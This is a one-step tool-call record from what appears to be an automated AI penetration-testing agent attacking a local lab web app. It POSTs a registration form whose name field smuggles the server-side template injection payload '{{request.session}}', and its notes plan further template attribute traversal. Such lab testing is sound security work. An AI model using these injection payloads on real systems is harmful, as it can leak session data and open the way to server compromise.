# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 提交{{request.session}}到step1并跟随重定向至step2获取session，为后续GET step3做准备","directly_call_identifier":"step1_submit_request_session_attr","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=ug3K77x562MdgvaS3v6TWAEkJ1kt7Me8","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=IRRBYXm7fcy8mqwoIZcR3MgRLEW8Bwxf2XKbVUJ2b4absLw6Bk8APcK1kv6ry8Bd\u0026name={{request.session}}\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"ssti_safe_attr_traverse","op":"doing"}]}
```

